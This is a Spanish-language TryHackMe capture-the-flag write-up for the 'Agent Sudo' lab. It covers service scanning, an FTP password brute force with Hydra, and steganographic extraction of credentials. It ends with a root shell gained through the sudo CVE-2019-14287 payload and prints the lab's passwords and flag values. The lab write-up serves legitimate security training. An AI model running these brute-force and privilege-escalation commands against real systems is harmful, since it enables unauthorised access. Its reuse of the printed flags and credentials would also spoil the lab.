---
layout: writeup
title: Agent Sudo - TryHackMe
excerpt: "Para resolver Agent Sudo realizamos un reconocimiento inicial identificando servicios FTP, SSH y HTTP. Durante la enumeración web se descubrió un comportamiento en la cabecera User-Agent que permitió obtener un usuario válido. Posteriormente, mediante fuerza bruta sobre FTP se obtuvieron credenciales y, a través de técnicas de esteganografía y decodificación, se accedió al sistema por SSH. Finalmente, se escalaron privilegios explotando una vulnerabilidad en sudo (CVE-2019-14287) para obtener acceso como root."
date: 2026-04-11
classes: wide
header:
  teaser: /assets/images/thm-writeup-agentSudo/agentSudo_logo.png
  teaser_home_page: true
  icon: /assets/images/tryhackme.png
categories:
  - TryHackMe
tags:
  - Linux
  - FTP
  - Bruteforce
  - Steganography
  - SSH
  - Sudo
  - CVE-2019-14287
---

![Logo Máquina Agent Sudo](/assets/images/thm-writeup-agentSudo/agentSudo_logo.png)

Para resolver Agent Sudo realizamos un reconocimiento inicial identificando servicios FTP, SSH y HTTP. Durante la enumeración web se descubrió un comportamiento en la cabecera `User-Agent` que permitió obtener un usuario válido. Posteriormente, mediante fuerza bruta sobre FTP se obtuvieron credenciales y, a través de técnicas de esteganografía y decodificación, se accedió al sistema por SSH. Finalmente, se escalaron privilegios explotando una vulnerabilidad en `sudo` (***CVE-2019-14287***) para obtener acceso como `root`.

## Reconocimiento

Primero, realizamos un escaneo con Nmap para descubrir los puertos y servicios que están expuestos en la máquina.

```bash
nmap -p- --open -sVC --min-rate 5000 -n -Pn <IP victima>
```

![Escaneo puertos Nmap](/assets/images/thm-writeup-agentSudo/scanPorts.png)

Como podemos ver, nos ha reportado varios puertos abiertos; el puerto 21 ***FTP***, el puerto 22 ***SSH*** y el puerto 80 servidor ***Apache***.

## Enumeración

Una vez hemos comprobado qué puertos están abiertos y que se está ejecutando en ellos, vamos a indagar más. 

Primero, el puerto 21 FTP es un protocolo que permite la transferencia de archivos entre un cliente y un servidor, pero no podemos acceder ya que necesitamos credenciales válidas.

Después, el puerto 22 SSH es un protocolo que nos permite entablar una conexión remota con la máquina víctima proporcionándonos una shell, pero no podemos acceder ya que necesitamos credenciales válidas.

Por último, el puerto 80 HTTP está sirviendo un servidor Apache. Si accedemos mediante el navegador a dicho servicio, podemos ver una página simple con solo texto.

```
http://<IP victima>/
```

![Acceso servidor Apache](/assets/images/thm-writeup-agentSudo/accesoServidorApache.png)

En dicha página nos dice si utilizamos nuestro propio ***codename*** en el `User-Agent`, podremos acceder al sitio. Para ello, vamos a intentar con la herramienta `curl` diferentes `User-Agent`. Al probar primero un caracter, damos que la letra `C` nos redirije hacia el archivo `agent_C_attention.php`. 

```bash
curl -A "C" http://<IP victima>/ -i
```

![Curl User Agent](/assets/images/thm-writeup-agentSudo/curlUserAgent.png)

Nos muestra un posible usuario `chris` y nos dice que su contraseña es débil.

```bash
http://<IP victima>/agent_C_attention.php
```

![Usuario Apache](/assets/images/thm-writeup-agentSudo/usuarioApache.png)

Para descubrir más sobre el sitio web, vamos a hacer descubrimientos de directorios/archivos en el servidor. Para ello, utilizaremos la herramienta Gobuster que nos reportará que directorios válidos podemos acceder.

```bash
gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://<IP victima>/ -x txt,php,html -t 100 -r
```

![Gobuster servidor Apache](/assets/images/thm-writeup-agentSudo/gobusterApache.png)

Nos ha reportado solo el archivo `index.php`, es decir, no existe ningún directorio o archivo más en el servidor Apache.

## Explotación

Teniendo todos los datos que hemos enumerado en la fase anterior, vamos a intentar acceder por el servicio FTP. Utilizamos la herramienta Hydra para realizar un ataque por diccionario con el usuario que hemos recogido y las contraseñas comunes almacenadas en el diccionario llamado `rockyou.txt`.

```bash
hydra -l chris -P /usr/share/wordlists/rockyou.txt ftp://<IP victima>
```

![Hydra Credenciales](/assets/images/thm-writeup-agentSudo/hydraCredenciales.png)

Nos reportó unas credenciales válidad para acceder al servicio FTP: `chris:crystal`. Si accedemos, podemos ver unos archivos llamados: `To_agentJ.txt`, `cute-alien.jpg` y `cutie.png`.

```bash
ftp chris@<IP victima>

dir

get To_agentJ.txt

get cute-alien.jpg

get cutie.png
```

![Archivos FTP](/assets/images/thm-writeup-agentSudo/archivosFTP.png)

Si miramos el archivo `To_agentJ.txt`, podemos ver que nos dice que la contraseña se almacena en las imagenes falsas. Esto se puede tratar de técnica de ***Esteganografía***, ocultar información dentro de imágenes.

```bash
cat To_agentJ.txt
```

![Archivo To_agent](/assets/images/thm-writeup-agentSudo/archivoToAgent.png)

Ahora, utilizamos la herramienta `binwalk` para extraer dicha información.

```bash
sudo binwalk -e cutie.png --run-as=root
```

![Binwalk Cutie](/assets/images/thm-writeup-agentSudo/binwalkCutie.png)

Al intentar con la imagen `cutie.png`, nos a extraido varios archivos, uno de ellos es un comprimido llamado `8702.zip`.

![Binwalk Archivos](/assets/images/thm-writeup-agentSudo/binwalkArchivos.png)

Este comprimido está protegido por contraseña. Para ello, obtenemos el hash para más tarde crackearlo.

```bash
zip2john 8702.zip > hash
```

![Obtener Hash](/assets/images/thm-writeup-agentSudo/obtenerHash.png)

Ahora. vamos a crackear dicho hash con la herramienta `john`. Al ejecutarlo, podemos ver que nos ha reporta una contraseña (`alien`).

```bash
john hash
```

![Crackear Hash](/assets/images/thm-writeup-agentSudo/crakearHash.png)

Ahora que hemos obtenido la contraseña, vamos a descomprimir y a obtener dichos archivos.

```bash
7z x 8702.zip -p"alien"
```

![Descomprimir ZIP](/assets/images/thm-writeup-agentSudo/descomprimirZIP.png)

Nos ha dado un archivo llamado `To_agentR.txt`. En su contenido podemos ver que nos proporciona una contraseña (`QXJlYTUx`) para dichas imagenes.

```bash
cat To_agentR.txt
```

![Contenido ToAgentR](/assets/images/thm-writeup-agentSudo/contenidoToAgentR.png)

Vemos que dicha contraseña está en `base64`, y si la desciframos nos dá la contraseña `Area51`.

```bash
echo "QXJlYTUx" | base64 -d
```

![Base64 Password](/assets/images/thm-writeup-agentSudo/base64Password.png)

Ahora, vamos a obtener los archivos de dichas imagenes, proporcionando la contraseña `Area51`. La unica imagen que tiene información es `cute-alien.jpg`, tiene un archivo llamado `message.txt`.

```bash
steghide extract -sf cute-alien.jpg
```

![Archivo Imagen](/assets/images/thm-writeup-agentSudo/archivoImagen.png)

El archivo `message.txt` contiene una contraseña (`hackerrules!`) que podemos utilizar y vá dirijida al usuario `james`.

```bash
cat message.txt
```

![Archivo Message](/assets/images/thm-writeup-agentSudo/archivoMessage.png)

Vamos a probar dichas credenciales que tenemos en el servicio SSH (`james:hackerrules!`).

```bash
ssh james@<IP victima>
```

![Acceso SSH](/assets/images/thm-writeup-agentSudo/accesoSSH.png)

Por último, podemos obtener la flag del usuario (`b03d975e8c92a7c04146cfa7a5a313c7`) del archivo `user_flag.txt` en su directorio personal.

```bash
cat user_flag.txt
```

![Flag User](/assets/images/thm-writeup-agentSudo/flagUser.png)

## Post-explotación

Ahora que tenemos acceso a la máquina víctima, solo debemos de elevar privilegios hacia el usuario `root`. Analizando un poco más la máquina, podemos ver que tenemos permisos de `sudo` para ejecutar `bash` con todos los usuarios menos con `root`.

```bash
sudo -l
```

![Sudo Permisos](/assets/images/thm-writeup-agentSudo/sudoPermisos.png)

Luego, vamos a obtener la versión de `sudo` para ver si tiene alguna vulnerabilidad. Dicha versión es la `1.8.21p2`.

```bash
sudo -V
```

![Sudo Versión](/assets/images/thm-writeup-agentSudo/sudoVersion.png)

Investigando, podemos ver que dicha versión es vulnerable por el `CVE-2019-14287`.

![Sudo CVE](/assets/images/thm-writeup-agentSudo/sudoCVE.png)

Para obtener una shell de `root` mediante dicha vulnerabilidad, solo debemos de ejecutar dicho payload y nos proporcionará dicha shell.

```bash
sudo -u#-1 /bin/bash
```

![Shell Root](/assets/images/thm-writeup-agentSudo/shellRoot.png)

Por último, podemos obtener la flag de root (`b53a02f55b57d4439e3341834d70c062`) del archivo `root.txt` en su directorio personal.

```bash
cat /root/root.txt
```

![Flag Root](/assets/images/thm-writeup-agentSudo/flagRoot.png)

## Conclusión

En esta máquina se identificaron varios servicios expuestos, destacando FTP, SSH y un servidor web. Durante la enumeración se descubrió un comportamiento en la cabecera `User-Agent` que permitió obtener un usuario válido, el cual fue utilizado en un ataque de fuerza bruta sobre FTP para obtener credenciales.

Tras acceder al sistema, se utilizaron técnicas de esteganografía y decodificación para obtener nuevas credenciales y acceder mediante SSH. Finalmente, se identificó una vulnerabilidad en `sudo` que permitió escalar privilegios a `root`, logrando el control total de la máquina.